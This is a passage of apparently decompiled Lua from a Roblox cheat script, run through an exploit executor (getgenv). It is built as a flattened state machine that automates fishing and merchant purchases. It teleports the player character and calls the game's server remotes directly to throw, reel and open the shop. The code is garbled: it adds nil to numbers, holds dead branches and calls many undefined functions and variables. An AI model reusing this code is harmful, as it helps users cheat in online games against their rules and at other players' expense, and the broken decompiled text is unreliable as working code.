											if not (r4_23) then
												r4_23 = nPCs:FindFirstChild("Travelling Merchant")
												if not (r4_23) then
													r4_23 = workspace:FindFirstChild("Traveling Merchant")
													if not (r4_23) then
														r4_23 = workspace:FindFirstChild("Travelling Merchant")
													end
												end
											end
										else
											if not (r4_23) then
												r4_23 = workspace:FindFirstChild("Traveling Merchant")
												if not (r4_23) then
													r4_23 = workspace:FindFirstChild("Travelling Merchant")
												end
											end
										end
										continue
									end
								end
							end
						end
						state = 89
					end
				end
			end
			if state == 1 then
				r1 = 232565354
				state = 2
			elseif state == 2 then
				while true do
					if not (task.wait()) then
						return
					end
					if not (getgenv().IsFishing) then
						getgenv().FishingBusy = false
					end
					r3 = getgenv().ScrollHoldLive ~= nil
					r1_1 = r1 + nil
					if r3 then
						r3 = getgenv().ScrollHoldLive()
					end
					if getgenv().FruitHold or r3 then
						upv1()
						if getgenv().FruitHold then
							getgenv().FruitHoldAck = true
							if r3 then
								state = 393
								break
							end
							state = 394
							break
						end
						if r3 then
							state = 393
							break
						end
						state = 394
						break
					end
					if getgenv().AutoMerchant or getgenv().AutoFishing then
						if not (getgenv().CraftingTrip) then
							character = upv3.Character
							if character then
								r3_1 = character:FindFirstChild("HumanoidRootPart")
								r7_2 = character:FindFirstChild("Humanoid")
							else
								r3_1 = character
								r7_2 = character
							end
							r4 = not character
							if character then
								if not r3_1 or not r7_2 or r7_2.Health <= 0 then
									state = 388
									break
								end
								state = 20
								break
							end
							if r4 or not r7_2 or r7_2.Health <= 0 then
								state = 388
								break
							end
							state = 20
							break
						else
							getgenv().AlreadyTweenFishing = false
							task.wait(0.2)
							r1 = r1_1 - 76742554
						end
					else
						getgenv().AlreadyTweenFishing = false
						if getgenv().IsFishing then
							upv1()
						end
						task.wait(0.1)
						r1 = r1_1 - 76742554
					end
				end
			elseif state == 393 then
				getgenv().ScrollAckFish = true
				state = 394
			elseif state == 394 then
				r3_2 = tick()
				local function updateFruitHoldAck()
					if (getgenv().ScrollHoldLive ~= nil) and getgenv().ScrollHoldLive() then
						while true do
							task.wait(0.1)
							if getgenv().FruitHold and getgenv().StoringFruit then
								if (tick() - r3_2) < (getgenv().FruitHoldMax or 30) then
									continue
								else
									if (getgenv().ScrollHoldLive ~= nil) and getgenv().ScrollHoldLive() then
										continue
									else
										getgenv().FruitHoldAck = false
										getgenv().ScrollAckFish = false
										getgenv().FruitHold = false
										task.wait(0.2)
										r1 = r1_1 - 76742554
										break
									end
								end
							else
								if (getgenv().ScrollHoldLive ~= nil) and getgenv().ScrollHoldLive() then
									continue
								else
									getgenv().FruitHoldAck = false
									getgenv().ScrollAckFish = false
									getgenv().FruitHold = false
									task.wait(0.2)
									r1 = r1_1 - 76742554
									break
								end
							end
						end
					else
						getgenv().FruitHoldAck = false
						getgenv().ScrollAckFish = false
						getgenv().FruitHold = false
						task.wait(0.2)
						r1 = r1_1 - 76742554
					end
				end
				if getgenv().FruitHold and getgenv().StoringFruit then
					if (tick() - r3_2) < (getgenv().FruitHoldMax or 30) then
						while true do
							task.wait(0.1)
							local function updateFruitHoldAck2()
								if (getgenv().ScrollHoldLive ~= nil) and getgenv().ScrollHoldLive() then
									return 2
								else
									getgenv().FruitHoldAck = false
									getgenv().ScrollAckFish = false
									getgenv().FruitHold = false
									task.wait(0.2)
									r1 = r1_1 - 76742554
									return 1
								end
							end
							if getgenv().FruitHold and getgenv().StoringFruit then
								if (tick() - r3_2) < (getgenv().FruitHoldMax or 30) then
									continue
								else
									local exitBranch = updateFruitHoldAck2()
									if exitBranch == 1 then
										break
									elseif exitBranch == 2 then
										continue
									end
								end
							else
								local exitBranch = updateFruitHoldAck2()
								if exitBranch == 1 then
									break
								elseif exitBranch == 2 then
									continue
								end
							end
						end
					else
						updateFruitHoldAck()
					end
				else
					updateFruitHoldAck()
				end
				state = 2
			elseif state == 388 then
				task.wait(1)
				r1 = r1_1 - 76742554
				state = 2
			elseif state == 20 then
				if getgenv().FishingLastCharacter ~= character then
					getgenv().FishingLastCharacter = character
					getgenv().AlreadyTweenFishing = false
					if getgenv().IsFishing then
						upv1()
					end
					if upv4.Enabled then
						upv5()
					end
					task.wait(1)
					r1 = r1_1 - 76742554
					state = 2
				else
					r7_6 = upv6:FindFirstChild("Compass")
					if r7_6 then
						r5_4 = r7_6:FindFirstChild("Compass")
						if r5_4 then
							r5_4 = r7_6.Compass:FindFirstChild("Guiders")
							if r5_4 then
								r5_4 = r7_6.Compass.Guiders:FindFirstChild("Traveling Merchant")
							end
						end
					else
						r5_4 = r7_6
					end
					if getgenv().AutoMerchant then
						if r3_1 then
							r1_1 = r1_1 + 333788818 - 333788818
							if r3_1.Position.Y < -500 then
								while true do
									if not (upv4.Enabled or getgenv().CraftingTrip) then
										TweenToLeaveFishman()
									end
									task.wait(1)
									r3_4 = upv3.Character
									if r3_4 then
										r3_4 = upv3.Character:FindFirstChild("HumanoidRootPart")
									end
									if not (upv3.Character) then
										state = 40
										break
									end
									if not (upv3.Character:FindFirstChild("Humanoid") and not (upv3.Character.Humanoid.Health <= 0)) then
										state = 40
										break
									end
									if r3_4 then
										if r3_4.Position.Y > -500 or not getgenv().AutoMerchant then
											state = 40
											break
										end
									else
										if not getgenv().AutoMerchant then
											state = 40
											break
										end
									end
								end
							else
								chooseNextState20()
							end
						else
							chooseNextState20()
						end
					else
						state = 166
					end
				end
			elseif state == 40 then
				if getgenv().AutoMerchant then
					if upv3.Character then
						if upv3.Character:FindFirstChild("Humanoid") then
							if upv3.Character.Humanoid.Health <= 0 then
								r1 = r1_1 - 76742554
								state = 2
							else
								chooseNextState20()
							end
						else
							r1 = r1_1 - 76742554
							state = 2
						end
					else
						r1 = r1_1 - 76742554
						state = 2
					end
				else
					r1 = r1_1 - 76742554
					state = 2
				end
			elseif state == 72 then
				if upv4.Enabled then
					upv5()
					local autoMerchant = getgenv().AutoMerchant
					r5_10 = not autoMerchant
					local function findTravelingMerchant()
						if not (r4_23) then
							r4_23 = workspace:FindFirstChild("Traveling Merchant")
							if not (r4_23) then
								r4_23 = workspace:FindFirstChild("Travelling Merchant")
							end
						end
					end
					local function findTravelingMerchant2()
						r4_23 = nPCs:FindFirstChild("Traveling Merchant")
						if not (r4_23) then
							r4_23 = nPCs:FindFirstChild("Travelling Merchant")
							if not (r4_23) then
								r4_23 = workspace:FindFirstChild("Traveling Merchant")
								if not (r4_23) then
									r4_23 = workspace:FindFirstChild("Travelling Merchant")
								end
							end
						end
					end
					local function updateTimeout()
						task.wait(0.1)
						if tick() - r5_13 > 12 then
							getgenv().timeout = true
							return 1
						else
							if r4_23 then
								return 1
							else
								if not getgenv().AutoMerchant then
									return 1
								else
									nPCs = workspace:FindFirstChild("NPCs")
									if nPCs then
										r4_23 = nPCs:FindFirstChild("Traveling Merchant")
										if not (r4_23) then
											r4_23 = nPCs:FindFirstChild("Travelling Merchant")
											if not (r4_23) then
												r4_23 = workspace:FindFirstChild("Traveling Merchant")
												if not (r4_23) then
													r4_23 = workspace:FindFirstChild("Travelling Merchant")
												end
											end
										end
									else
										if not (r4_23) then
											r4_23 = workspace:FindFirstChild("Traveling Merchant")
											if not (r4_23) then
												r4_23 = workspace:FindFirstChild("Travelling Merchant")
											end
										end
									end
									return 2
								end
							end
						end
					end
					if autoMerchant then
						if r4_15 or getgenv().CraftingTrip then
							r5_10 = r4_15
							getgenv().AlreadyTweenFishing = false
							r1 = r1_1 - 76742554
							state = 2
						else
							r5_10 = r4_15
							r5_13 = tick()
							r4_23 = nil
							nPCs = workspace:FindFirstChild("NPCs")
							if nPCs then
								findTravelingMerchant2()
							else
								findTravelingMerchant()
							end
							while true do
								local exitBranch = updateTimeout()
								if exitBranch == 1 then
									break
								elseif exitBranch == 2 then
									continue
								end
							end
							state = 89
						end
					else
						if r5_10 or getgenv().CraftingTrip then
							r5_10 = r5_10
							getgenv().AlreadyTweenFishing = false
							r1 = r1_1 - 76742554
							state = 2
						else
							r5_10 = r5_10
							r5_13 = tick()
							r4_23 = nil
							nPCs = workspace:FindFirstChild("NPCs")
							if nPCs then
								findTravelingMerchant2()
							else
								findTravelingMerchant()
							end
							while true do
								local exitBranch = updateTimeout()
								if exitBranch == 1 then
									break
								elseif exitBranch == 2 then
									continue
								end
							end
							state = 89
						end
					end
				else
					updateAlreadyTweenFishing3()
				end
			elseif state == 89 then
				if getgenv().AutoMerchant then
					local function updateTimeout2()
						getgenv().timeout = false
						upv15("merchant NPC never appeared")
						if getgenv().AutoMerchant then
							state = 166
						else
							r1 = r1_1 - 76742554
							state = 2
						end
					end
					if r4_23 then
						if not getgenv().timeout then
							getgenv().timeout = false
							r5_15 = tick()
							while true do
								task.wait(0.1)
								if r4_23:FindFirstChild("HumanoidRootPart") or not r4_23.Parent then
									state = 100
									break
								end
								r3_36 = tick() - r5_15
								if r3_36 > (tonumber(getgenv().MerchantSettleWait) or 3) or not getgenv().AutoMerchant then
									state = 100
									break
								end
							end
						else
							updateTimeout2()
						end
					else
						updateTimeout2()
					end
				else
					r1 = r1_1 - 76742554
					state = 2
				end
			elseif state == 100 then
				r5_18 = upv3.Character
				if r5_18 then
					r5_18 = upv3.Character:FindFirstChild("HumanoidRootPart")
				end
				r7_6 = r4_23:FindFirstChild("HumanoidRootPart")
				if not (r7_6) then
					r7_6 = r4_23.PrimaryPart
					if not (r7_6) then
						r7_6 = r4_23:FindFirstChildWhichIsA("BasePart")
					end
				end
				local function chooseNextState21()
					upv15("merchant NPC had no root part")
					r1_1 = r1_1 + nil - 76742554
					if getgenv().AutoMerchant then
						state = 166
					else
						r1 = r1_1 - 76742554
						state = 2
					end
				end
				if r5_18 then
					if r7_6 then
						r9_5 = tonumber(getgenv().ShopOpenTries) or 5
						r12_1 = tonumber(getgenv().ShopOpenWait) or 1.5
						r22_2 = nil
						r8_3 = 1
						if 1 <= 0 then
							if r8_3 >= r9_5 then
								chooseNextState19()
							else
								state = 141
							end
						else
							if r8_3 <= r9_5 then
								chooseNextState19()
							else
								state = 141
							end
						end
					else
						chooseNextState21()
					end
				else
					chooseNextState21()
				end
			elseif state == 125 then
				if (r5_21.Position - r7_12.Position).Magnitude > 20 then
					r5_21.CFrame = r7_12.CFrame * CFrame.new(0, 0, -4) * CFrame.Angles(0, 3.1415926535897931, 0)
					task.wait(0.5)
				end
				pcall(function()
					local s11 = {}
					s11[1] = "OpenShop"
					local events = game:GetService("ReplicatedStorage"):WaitForChild("Events")
					events:WaitForChild("TravelingMerchentRemote"):InvokeServer(unpack(s11))
				end)
				r3_49 = tick()
				while true do
					task.wait(0.1)
					r22_2 = upv10()
					if r22_2 then
						if upv11(r22_2) or tick() - r3_49 > r12_1 or not getgenv().AutoMerchant then
							state = 132
							break
						end
					else
						if tick() - r3_49 > r12_1 or not getgenv().AutoMerchant then
							state = 132
							break
						end
					end
				end
			elseif state == 132 then
				if r22_2 then
					if upv11(r22_2) then
						state = 141
					else
						state = 135
					end
				else
					state = 135
				end
			elseif state == 141 then
				if r22_2 then
					r3_45 = upv11(r22_2)
				else
					r3_45 = r22_2
				end
				r10_13 = false
				if r3_45 then
					task.wait(0.5)
					getgenv().stockId = getCurrentMerchantStockId()
					r17_4 = r22_2:FindFirstChild("Main") or r22_2
					r18_2 = r17_4:FindFirstChild("List") or r17_4
					r3_50 = r18_2:FindFirstChild("Redeemables")
					local function checkUIListLayout()
						r9_7 = {}
						r3_52, r4_29, r5_23 = ipairs(r3_50:GetChildren())
						while true do
							r4_31, r5_26 = stateF152(stateT152, stateC152)
							if r4_31 ~= nil then
								stateC152 = r4_31
								if not (r5_26:IsA("UIListLayout")) and not (r5_26:IsA("UIGridLayout")) and not (r5_26:IsA("UIPadding")) then
									table.insert(r9_7, r5_26.Name)
								end
								continue
							else
								r4_30 = upv12(getgenv().SelectedMerchantItems)
								if #r4_30 ~= 0 then
									r7_13, r8_5, r9_8 = ipairs(r4_30)
									while true do
										r8_6, r9_9 = stateF156(stateT156, stateC156)
										if r8_6 ~= nil then
											stateC156 = r8_6
											if getgenv().AutoMerchant then
												upv13(r9_9, r22_2)
												continue
											else
												break
											end
										else
											break
										end
									end
								end
								break
							end
						end
					end
					if r3_50 then
						checkUIListLayout()
					else
						r3_50 = r18_2:FindFirstChild("Items")
						if r3_50 then
							checkUIListLayout()
						else
							r4_30 = upv12(getgenv().SelectedMerchantItems)
							if #r4_30 ~= 0 then
								r7_13, r8_5, r9_8 = ipairs(r4_30)
								while true do
									r8_6, r9_9 = stateF156(stateT156, stateC156)
									if r8_6 ~= nil then
										stateC156 = r8_6
										if getgenv().AutoMerchant then
											upv13(r9_9, r22_2)
											continue
										else
											break
										end
									else
										break
									end
								end
							end
						end
					end
					state = 159
				else
					task.wait(0.5)
					local r5_22 = fab_4()
					r7_6 = 214923021
					pcall(r5_22)
					if r10_13 then
						upv14()
					else
						upv15("shop GUI never opened")
					end
					if getgenv().AutoMerchant then
						state = 166
					else
						r1 = r1_1 - 76742554
						state = 2
					end
				end
			elseif state == 159 then
				r10_13 = true
				task.wait(0.5)
				local r5_22 = fab_4()
				r7_6 = 214923021
				pcall(r5_22)
				if r10_13 then
					upv14()
				else
					upv15("shop GUI never opened")
				end
				if getgenv().AutoMerchant then
					state = 166
				else
					r1 = r1_1 - 76742554
					state = 2
				end
			elseif state == 166 then
				if getgenv().AutoMerchant or getgenv().AutoFishing then
					if getgenv().AutoMerchant and not getgenv().AutoFishing then
						r1 = r1_1 - 76742554
						state = 2
					else
						if upv16() then
							runTweenToFishing()
						else
							if getgenv().CraftingTrip then
								r1 = r1_1 - 76742554
								state = 2
							else
								TweenToRodShop()
								while true do
									task.wait(1)
									if not (upv3.Character) then
										state = 174
										break
									end
									if not (upv3.Character:FindFirstChild("Humanoid") and not (upv3.Character.Humanoid.Health <= 0) and not (upv4.Enabled == false or not getgenv().AutoFishing) and not getgenv().CraftingTrip) then
										state = 174
										break
									end
								end
							end
						end
					end
				else
					r1 = r1_1 - 76742554
					state = 2
				end
			elseif state == 238 then
				if upv19() then
					if upv4.Enabled then
						r1 = r1_2 - 264727034
						state = 2
					else
						if getgenv().RodTravelHold then
							getgenv().RodTravelHold = false
						end
						if upv20() then
							character2 = upv3.Character
							if character2 then
								r20_2 = character2:FindFirstChild("HumanoidRootPart")
								r21_1 = character2:FindFirstChild("Humanoid")
							else
								r20_2 = character2
								r21_1 = character2
							end
							r3_16 = not character2
							if character2 then
								if not r20_2 or not r20_2.Parent or not r21_1 or r21_1.Health <= 0 then
									getgenv().AlreadyTweenFishing = false
									task.wait(0.5)
									r1 = r1_2 - 264727034
									state = 2
								else
									state = 251
								end
							else
								if r3_16 or not r20_2.Parent or not r21_1 or r21_1.Health <= 0 then
									getgenv().AlreadyTweenFishing = false
									task.wait(0.5)
									r1 = r1_2 - 264727034
									state = 2
								else
									state = 251
								end
							end
						else
							task.wait(1)
							r1 = r1_2 - 264727034
							state = 2
						end
					end
				else
					getgenv().AlreadyTweenFishing = false
					r1 = r1_2 - 264727034
					state = 2
				end
			elseif state == 251 then
				getgenv().AlreadyTweenFishing = true
				getgenv().FishingBusy = true
				upv22()
				if getgenv().IsFishing then
					if character2 then
						state = 319
					else
						r1 = r1_2 - 264727034
						state = 2
					end
				else
					if getgenv().CraftingTrip then
						r1 = r1_2 - 264727034
						state = 2
					else
						if getgenv().CurrentFishingSessionKey or getgenv().CurrentFishingActionKey then
							getgenv().StaleSessions = (getgenv().StaleSessions or 0) + 1
							endFishingSession()
							task.wait(0.2)
						end
						if upv23() == false then
							getgenv().StanceDrops = (getgenv().StanceDrops or 0) + 1
							task.wait(0.2)
						end
						r5_11 = tick()
						getgenv().ReleaseFishingHook()
						task.wait(0.1)
						r9_4 = upv24(r20_2)
						action = upv7:WaitForChild("Fishing"):WaitForChild("Remotes"):WaitForChild("Action")
						r25_1 = action:InvokeServer({ Action = "Throw", Goal = r9_4, Bait = upv22() })
						if type(r25_1) == "table" and r25_1.Accepted == true then
							sessionKey = r25_1.SessionKey
							actionKey2 = r25_1.ActionKey
							getgenv().CurrentFishingSessionKey = sessionKey
							getgenv().CurrentFishingActionKey = actionKey2
							local r4_24 = function()
								local s11 = upv3.Name .. "'s hook"
								local effects = workspace:FindFirstChild("Effects")
								if not (effects) then return end
								local s7_1 = effects:WaitForChild(s11, 3)
								if not (s7_1) then return end
								s7_1.CFrame = CFrame.new(r9_4)
								local bodyPosition = Instance.new("BodyPosition")
								bodyPosition.MaxForce = Vector3.new(0, 2e9, 0)
								bodyPosition.Position = r9_4
								bodyPosition.Parent = s7_1
								s7_1.AssemblyLinearVelocity = Vector3.zero
								return
							end
							task.spawn(r4_24)
							r12 = false
							r15 = 0
							r15 += 1
							r26_1 = action:InvokeServer({ Action = "Landed", SessionKey = sessionKey, ActionKey = actionKey2 })
							if r15 == 1 then
								describeReply(r26_1)
							end
							if type(r26_1) ~= "table" then
								task.wait(0.1)
							else
								updateCurrentFishingActionKey()
							end
							if r20_2 then
								chooseNextState18()
							else
								r30_1 = r20_2
								r31_1 = r20_2
								r32_6 = r20_2
								state = 296
							end
						else
							r3_35 = getgenv()
							r5_17 = getgenv().ThrowsRefused or 0
							r1_3 = r1_2 + nil
							r3_35.ThrowsRefused = r5_17 + 1
							getgenv().ThrowRefusedStreak = (getgenv().ThrowRefusedStreak or 0) + 1
							if type(r25_1) ~= "table" then
								local r3_39 = "the server returned " .. typeof(r25_1)
							else
								r3_40 = "Accepted=" .. tostring(r25_1.Accepted)
								if r25_1.Reason then
									r3_40 ..= ", Reason=" .. tostring(r25_1.Reason)
								end
								if r25_1.Message then
									local r3_44 = r3_40 .. ", Message=" .. tostring(r25_1.Message)
								end
							end
							fishingSpotCF = getgenv().FishingSpotCF
							if fishingSpotCF and r20_2 then
								math.floor((fishingSpotCF.Position - r20_2.Position).Magnitude)
							end
							local lastAcceptedGoal = getgenv().LastAcceptedGoal
							r3_43 = getgenv().ThrowRefusedStreak or 1
							r4_25 = getgenv().ThrowResetAfter or 3
							if r4_25 <= r3_43 and r3_43 % r4_25 == 0 then
								getgenv().ForceClearFishingSession()
							end
							task.wait(math.min(r3_43 * 1.5, getgenv().ThrowMaxBackoff or 20))
							r1_2 = r1_3 - 76742554
							if character2 then
								state = 319
							else
								r1 = r1_2 - 264727034
								state = 2
							end
						end
					end
				end
			elseif state == 319 then
				if r21_1 then
					if upv26(character2) then
						local function chooseNextState22()
							if r20_2 then
								medium2 = r20_2:FindFirstChild("Medium")
								r36_1 = r20_2:FindFirstChild("Large")
								r37_1 = r20_2:FindFirstChild("Small")
								r38_1 = r20_2:FindFirstChild("Giant")
								if medium2 then
									if medium2:IsA("Sound") then
										if getgenv().IsFishing then
											state = 343
										else
											r1 = r1_2 - 264727034
											state = 2
										end
									else
										state = 333
									end
								else
									state = 333
								end
							else
								r36_1 = r20_2
								r37_1 = r20_2
								r38_1 = r20_2
								state = 333
							end
						end
						if getgenv().IsFishing then
							r3_24 = tick()
							r4_21 = getgenv().FishingCastAt
							if not (r4_21) then
								r4_21 = tick()
							end
							r3_29 = r3_24 - r4_21
							fishingCastMaxLife = getgenv().FishingCastMaxLife
							if fishingCastMaxLife then
								if fishingCastMaxLife < r3_29 then
									getgenv().FishingDeadCasts = (getgenv().FishingDeadCasts or 0) + 1
									upv1()
									r1 = r1_2 - 264727034
									state = 2
								else
									chooseNextState22()
								end
							else
								if r3_29 > 45 then
									getgenv().FishingDeadCasts = (getgenv().FishingDeadCasts or 0) + 1
									upv1()
									r1 = r1_2 - 264727034
									state = 2
								else
									chooseNextState22()
								end
							end
						else
							chooseNextState22()
						end
					else
						endFishingSession()
						r1 = r1_2 - 264727034
						state = 2
					end
				else
					r1 = r1_2 - 264727034
					state = 2
				end
			elseif state == 343 then
				getgenv().FishingReeled = true
				r3_33 = tick()
				while true do
					task.wait(0.2)
					if tick() - r3_33 >= 8 or not getgenv().AutoFishing then
						r5_16 = tick()
						action2 = upv7:WaitForChild("Fishing"):WaitForChild("Remotes"):WaitForChild("Action")
						state = 346
						break
					end
				end
			elseif state == 346 then
				while true do
					r41_1 = action2:InvokeServer({
						Action = "Reel",
						SessionKey = getgenv().CurrentFishingSessionKey,
						ActionKey = getgenv().CurrentFishingActionKey,
					})
					if not (type(r41_1) ~= "table" or not r41_1.ActionKey) then
						local actionKey = r41_1.ActionKey
						getgenv().CurrentFishingActionKey = actionKey
					end
					task.wait(0.1)
					if r20_2 then
						r41_3 = r20_2:FindFirstChild("Medium")
						r42_1 = r20_2:FindFirstChild("Large")
						r43_1 = r20_2:FindFirstChild("Small")
						r44_1 = r20_2:FindFirstChild("Giant")
					else
						r41_3 = r20_2
						r42_1 = r20_2
						r43_1 = r20_2
						r44_1 = r20_2
					end
					if upv26(character2) then
						if r41_3 then
							r41_3:Destroy()
						end
						if r42_1 then
							r42_1:Destroy()
						end
						if r43_1 then
							r43_1:Destroy()
						end
						if r44_1 then
							r44_1:Destroy()
						end
						r3_48 = not r41_3
						if r41_3 then
							if r3_48 and not r43_1 and not r44_1 or not getgenv().IsFishing or not getgenv().AutoFishing or tick() - r5_16 > 5 then
								break
							else
								continue
							end
						else
							if not r42_1 and not r43_1 and not r44_1 or not getgenv().IsFishing or not getgenv().AutoFishing or tick() - r5_16 > 5 then
								break
							else
								continue
							end
						end
					else
						getgenv().IsFishing = false
						break
					end
				end
				task.wait(0.1)
				r44_3 = action2:InvokeServer({
					Action = "HookReturning",
					SessionKey = getgenv().CurrentFishingSessionKey,
					ActionKey = getgenv().CurrentFishingActionKey,
				})
				if not (type(r44_3) ~= "table" or not r44_3.ActionKey) then
					local actionKey = r44_3.ActionKey
					getgenv().CurrentFishingActionKey = actionKey
				end
				task.wait(0.1)
				action2:InvokeServer({
					Action = "Cancel",
					SessionKey = getgenv().CurrentFishingSessionKey,
					ActionKey = getgenv().CurrentFishingActionKey,
				})
				getgenv().LastFishingSessionKey = getgenv().CurrentFishingSessionKey
				getgenv().LastFishingActionKey = getgenv().CurrentFishingActionKey
				getgenv().CurrentFishingSessionKey = nil
				getgenv().CurrentFishingActionKey = nil
				getgenv().IsFishing = false
				getgenv().FishingReeled = false
				r1_2 = r1_2 - 86038354 + 86038354
				r1 = r1_2 - 264727034
				state = 2
			elseif state == 333 then
				local function chooseNextState23()
					if r37_1 then
						if r37_1:IsA("Sound") then
							if getgenv().IsFishing then
								state = 343
							else
								r1 = r1_2 - 264727034
								state = 2
							end
						else
							if r38_1 then
								if r38_1:IsA("Sound") and getgenv().IsFishing then
									state = 343
								else
									r1 = r1_2 - 264727034
									state = 2
								end
							else
								r1 = r1_2 - 264727034
								state = 2
							end
						end
					else
						if r38_1 then
							if r38_1:IsA("Sound") and getgenv().IsFishing then
								state = 343
							else
								r1 = r1_2 - 264727034
								state = 2
							end
						else
							r1 = r1_2 - 264727034
							state = 2
						end
					end
				end
				if r36_1 then
					if r36_1:IsA("Sound") then
						if getgenv().IsFishing then
							state = 343
						else
							r1 = r1_2 - 264727034
							state = 2
						end
					else
						chooseNextState23()
					end
				else
					chooseNextState23()
				end
			elseif state == 311 then
				updateLastAcceptedGoal()
			elseif state == 296 then
				local function chooseNextState24()
					if r31_1 then
						if r31_1:IsA("Sound") then
							r12 = true
							state = 311
						else
							if r32_6 then
								if r32_6:IsA("Sound") then
									r12 = true
									state = 311
								else
									state = 305
								end
							else
								state = 305
							end
						end
					else
						if r32_6 then
							if r32_6:IsA("Sound") then
								r12 = true
								state = 311
							else
								state = 305
							end
						else
							state = 305
						end
					end
				end
				if r30_1 then
					if r30_1:IsA("Sound") then
						r12 = true
						state = 311
					else
						chooseNextState24()
					end
				else
					chooseNextState24()
				end
			elseif state == 305 then
				if r12 then
					state = 311
				else
					if r15 > 50 or not getgenv().AutoFishing then
						updateLastAcceptedGoal()
					else
						if tick() - r5_11 > 5 then
							updateLastAcceptedGoal()
						else
							r15 += 1
							r26_1 = action:InvokeServer({ Action = "Landed", SessionKey = sessionKey, ActionKey = actionKey2 })
							if r15 == 1 then
								describeReply(r26_1)
							end
							if type(r26_1) ~= "table" then
								task.wait(0.1)
							else
								updateCurrentFishingActionKey()
							end
							if r20_2 then
								chooseNextState18()
							else
								r30_1 = r20_2
								r31_1 = r20_2
								r32_6 = r20_2
								state = 296
							end
						end
					end
				end
			elseif state == 204 then
				while true do
					task.wait(1)
					r3_13 = upv6:FindFirstChild("Compass")
					if r3_13 then
						r3_13 = upv6.Compass:FindFirstChild("Compass")
						if r3_13 then
							r3_13 = upv6.Compass.Compass:FindFirstChild("Guiders")
							if r3_13 then
								r3_13 = upv6.Compass.Compass.Guiders:FindFirstChild("Traveling Merchant")
							end
						end
					end
					if not (getgenv().AutoFishing) then
						if upv4.Enabled then
							upv5()
							state = 220
							break
						end
						state = 220
						break
					end
					if not (upv3.Character) then
						state = 220
						break
					end
					if not (upv3.Character:FindFirstChild("Humanoid") and not (upv3.Character.Humanoid.Health <= 0)) then
						state = 220
						break
					end
					r4_17 = upv4.Enabled == false
					if r4_17 then
						state = 220
						break
					end
					r4_17 = getgenv().CraftingTrip
					if r4_17 then
						state = 220
						break
					end
					if not (r3_13) then
						state = 217
						break
					end
					r3_13 = r3_13.Visible == true
					if not (r3_13) then
						state = 217
						break
					end
					r4_17 = getgenv().AutoMerchant
					if r4_17 and not getgenv().AlreadyGoToMerchant then
						state = 220
						break
					end
				end
			elseif state == 220 then
				local function updateFishingArrivalFails()
					if getgenv().AutoFishing or getgenv().AutoMerchant then
						if upv3.Character then
							if upv3.Character:FindFirstChild("Humanoid") then
								if upv3.Character.Humanoid.Health <= 0 then
									r1 = r1_2 - 264727034
									state = 2
								else
									endFishingSession()
									task.wait(0.5)
									if upv19() then
										state = 238
									else
										getgenv().FishingArrivalFails = (getgenv().FishingArrivalFails or 0) + 1
										getgenv().AlreadyTweenFishing = false
										task.wait(0.5)
										r1 = r1_2 + nil - 341469588
										state = 2
									end
								end
							else
								r1 = r1_2 - 264727034
								state = 2
							end
						else
							r1 = r1_2 - 264727034
							state = 2
						end
					else
						getgenv().AlreadyTweenFishing = false
						r1 = r1_2 - 264727034
						state = 2
					end
				end
				if upv6:FindFirstChild("Compass") then
					if upv6.Compass:FindFirstChild("Compass") then
						if upv6.Compass.Compass:FindFirstChild("Guiders") then
							local travelingMerchant = upv6.Compass.Compass.Guiders:FindFirstChild("Traveling Merchant")
							if travelingMerchant and travelingMerchant.Visible == true and getgenv().AutoMerchant and not getgenv().AlreadyGoToMerchant and getgenv().stockId ~= getgenv().newStockId then
								upv5()
								r1 = r1_2 - 264727034
								state = 2
							else
								updateFishingArrivalFails()
							end
						else
							updateFishingArrivalFails()
						end
					else
						updateFishingArrivalFails()
					end
				else
					updateFishingArrivalFails()
				end
			elseif state == 217 then
				r4_17 = r3_13
				if r4_17 then
					state = 220
				else
					state = 204
				end
			elseif state == 174 then
				if upv3.Character then
					if upv3.Character:FindFirstChild("Humanoid") then
						if upv3.Character.Humanoid.Health <= 0 then
							r1 = r1_1 - 76742554
							state = 2
						else
							if getgenv().AutoFishing then
								r5_5 = tick()
								task.wait(1)
								if upv3.Character then
									findHumanoidRootPart3()
								else
									r4_10 = math.huge
								end
								rodShopRange = getgenv().RodShopRange
								if rodShopRange then
									if rodShopRange < r4_10 then
										if not (upv4.Enabled) then
											TweenToRodShop()
										end
										state = 195
									else
										state = 395
									end
								else
									if r4_10 > 25 then
										if not (upv4.Enabled) then
											TweenToRodShop()
										end
										state = 195
									else
										state = 395
									end
								end
							else
								r1 = r1_1 - 76742554
								state = 2
							end
						end
					else
						r1 = r1_1 - 76742554
						state = 2
					end
				else
					r1 = r1_1 - 76742554
					state = 2
				end
			elseif state == 195 then
				if upv16() or not getgenv().AutoFishing or tick() - r5_5 > 20 or not upv18() then
					if getgenv().AutoFishing then
						runTweenToFishing()
					else
						r1 = r1_1 - 76742554
						state = 2
					end
				else
					task.wait(1)
					if upv3.Character then
						findHumanoidRootPart3()
					else
						r4_10 = math.huge
					end
					rodShopRange = getgenv().RodShopRange
					if rodShopRange then
						if rodShopRange < r4_10 then
							if not (upv4.Enabled) then
								TweenToRodShop()
							end
							state = 195
						else
							state = 189
						end
					else
						if r4_10 > 25 then
							if not (upv4.Enabled) then
								TweenToRodShop()
							end
							state = 195
						else
							state = 189
						end
					end
				end
			elseif state == 189 then
				chooseNextState17()
			elseif state == 135 then
				if R_1 <= 0 then
					if v_1 >= q_1 then
						chooseNextState19()
					else
						state = 141
					end
				else
					if v_1 <= q_1 then
						chooseNextState19()
					else
						state = 141
					end
				end
			elseif state == 71 then
				if upv4.Enabled then
					task.wait(0.2)
					if upv7:FindFirstChild("CompassGuider") then
						if not (upv7.CompassGuider:FindFirstChild("Traveling Merchant")) then
							r4_15 = true
						end
					else
						r4_15 = true
					end
					local autoMerchant = getgenv().AutoMerchant
					r5_7 = not autoMerchant
					if autoMerchant then
						chooseNextState16()
					else
						chooseNextState15()
					end
				else
					updateAlreadyTweenFishing3()
				end
			elseif state == 52 then
				r3_8 = "0"
				r7_6 = tonumber(r3_8) or 0
				r3_11 = upv7:FindFirstChild("CompassGuider")
				if r3_11 then
					r3_11 = upv7.CompassGuider:FindFirstChild("Traveling Merchant")
				end
				if r7_6 > 0 then
					if r5_4 then
						if r5_4.Visible == true then
							if r3_11 and upv8() then
								if getgenv().CraftingTrip then
									r1 = r1_1 - 76742554
									state = 2
								else
									upv9()
									r4_15 = false
									task.wait(0.2)
									if upv7:FindFirstChild("CompassGuider") then
										if not (upv7.CompassGuider:FindFirstChild("Traveling Merchant")) then
											r4_15 = true
										end
									else
										r4_15 = true
									end
									local autoMerchant = getgenv().AutoMerchant
									r5_7 = not autoMerchant
									if autoMerchant then
										chooseNextState16()
									else
										chooseNextState15()
									end
								end
							else
								state = 166
							end
						else
							state = 166
						end
					else
